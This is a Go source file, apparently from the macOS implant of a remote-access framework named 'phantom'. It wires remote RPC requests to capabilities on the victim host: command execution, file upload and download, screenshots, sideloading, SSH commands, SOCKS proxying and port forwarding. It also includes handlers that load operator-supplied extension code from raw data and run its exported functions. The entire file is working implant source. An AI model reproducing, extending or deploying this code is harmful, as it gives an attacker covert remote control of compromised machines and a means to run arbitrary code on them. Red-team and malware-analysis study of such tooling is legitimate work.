package handlers


import (
	"os"
	"os/user"
	"strconv"
	"syscall"

	"github.com/cryptdefender3232/phantom/implant/phantom/extension"
	"github.com/cryptdefender3232/phantom/implant/phantom/mount"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"
)

var (
	darwinHandlers = map[uint32]RPCHandler{
		pb.MsgPsReq:              psHandler,
		pb.MsgTerminateReq:       terminateHandler,
		pb.MsgPing:               pingHandler,
		pb.MsgLsReq:              dirListHandler,
		pb.MsgDownloadReq:        downloadHandler,
		pb.MsgUploadReq:          uploadHandler,
		pb.MsgCdReq:              cdHandler,
		pb.MsgPwdReq:             pwdHandler,
		pb.MsgRmReq:              rmHandler,
		pb.MsgMkdirReq:           mkdirHandler,
		pb.MsgMvReq:              mvHandler,
		pb.MsgCpReq:              cpHandler,
		pb.MsgIfconfigReq:        ifconfigHandler,
		pb.MsgExecuteReq:         executeHandler,
		pb.MsgExecuteChildrenReq: executeChildrenHandler,
		pb.MsgEnvReq:             getEnvHandler,
		pb.MsgSetEnvReq:          setEnvHandler,
		pb.MsgUnsetEnvReq:        unsetEnvHandler,
		pb.MsgChtimesReq:         chtimesHandler,
		pb.MsgGrepReq:            grepHandler,

		pb.MsgScreenshotReq: screenshotHandler,
		pb.MsgNetstatReq:    netstatHandler,

		pb.MsgSideloadReq: sideloadHandler,
		pb.MsgMountReq:    mountHandler,

		pb.MsgReconfigureReq: reconfigureHandler,
		pb.MsgSSHCommandReq:  runSSHCommandHandler,

		pb.MsgRegisterExtensionReq: registerExtensionHandler,
		pb.MsgCallExtensionReq:     callExtensionHandler,
		pb.MsgListExtensionsReq:    listExtensionsHandler,

		pb.MsgRegisterWasmExtensionReq:   registerWasmExtensionHandler,
		pb.MsgDeregisterWasmExtensionReq: deregisterWasmExtensionHandler,
		pb.MsgListWasmExtensionsReq:      listWasmExtensionsHandler,

		pb.MsgWGStartPortFwdReq:   wgStartPortfwdHandler,
		pb.MsgWGStopPortFwdReq:    wgStopPortfwdHandler,
		pb.MsgWGListForwardersReq: wgListTCPForwardersHandler,
		pb.MsgWGStartSocksReq:     wgStartSocksHandler,
		pb.MsgWGStopSocksReq:      wgStopSocksHandler,
		pb.MsgWGListSocksReq:      wgListSocksServersHandler,
	}
)

func GetSystemHandlers() map[uint32]RPCHandler {
	return darwinHandlers
}


func registerExtensionHandler(data []byte, resp RPCResponse) {
	registerReq := &pb.RegisterExtensionReq{}

	err := proto.Unmarshal(data, registerReq)
	if err != nil {
		return
	}

	ext := extension.NewDarwinExtension(registerReq.Data, registerReq.Name, registerReq.OS, registerReq.Init)
	extension.Add(ext)
	err = ext.Load()
	registerResp := &pb.RegisterExtension{
		Response: &commonpb.Response{},
	}
	if err != nil {
		registerResp.Response.Err = err.Error()
	}
	data, err = proto.Marshal(registerResp)
	resp(data, err)
}

func callExtensionHandler(data []byte, resp RPCResponse) {
	callReq := &pb.CallExtensionReq{}

	err := proto.Unmarshal(data, callReq)
	if err != nil {
		return
	}

	callResp := &pb.CallExtension{
		Response: &commonpb.Response{},
	}
	gotOutput := false
	err = extension.Run(callReq.Name, callReq.Export, callReq.Args, func(out []byte) {
		gotOutput = true
		callResp.Output = out
		data, err = proto.Marshal(callResp)
		resp(data, err)
	})
	if err != nil || !gotOutput {
		if err != nil {
			callResp.Response.Err = err.Error()
		}
		data, err = proto.Marshal(callResp)
		resp(data, err)
	}
}

func listExtensionsHandler(data []byte, resp RPCResponse) {
	lstReq := &pb.ListExtensionsReq{}
	err := proto.Unmarshal(data, lstReq)
	if err != nil {
		return
	}

	exts := extension.List()
	lstResp := &pb.ListExtensions{
		Response: &commonpb.Response{},
		Names:    exts,
	}
	data, err = proto.Marshal(lstResp)
	resp(data, err)
}

func mountHandler(data []byte, resp RPCResponse) {
	mountReq := &pb.MountReq{}
	err := proto.Unmarshal(data, mountReq)
	if err != nil {
		return
	}

	mountData, err := mount.GetMountInformation()
	mountResp := &pb.Mount{
		Info:     mountData,
		Response: &commonpb.Response{},
	}

	if err != nil {
		mountResp.Response.Err = err.Error()
	}

	data, err = proto.Marshal(mountResp)
	resp(data, err)
}

func getUid(fileInfo os.FileInfo) string {
	uid := int32(fileInfo.Sys().(*syscall.Stat_t).Uid)
	uid_str := strconv.FormatUint(uint64(uid), 10)
	usr, err := user.LookupId(uid_str)
	if err != nil {
		return ""
	}
	return usr.Name
}

func getGid(fileInfo os.FileInfo) string {
	gid := int32(fileInfo.Sys().(*syscall.Stat_t).Gid)
	gid_str := strconv.FormatUint(uint64(gid), 10)
	grp, err := user.LookupGroupId(gid_str)
	if err != nil {
		return ""
	}
	return grp.Name
}
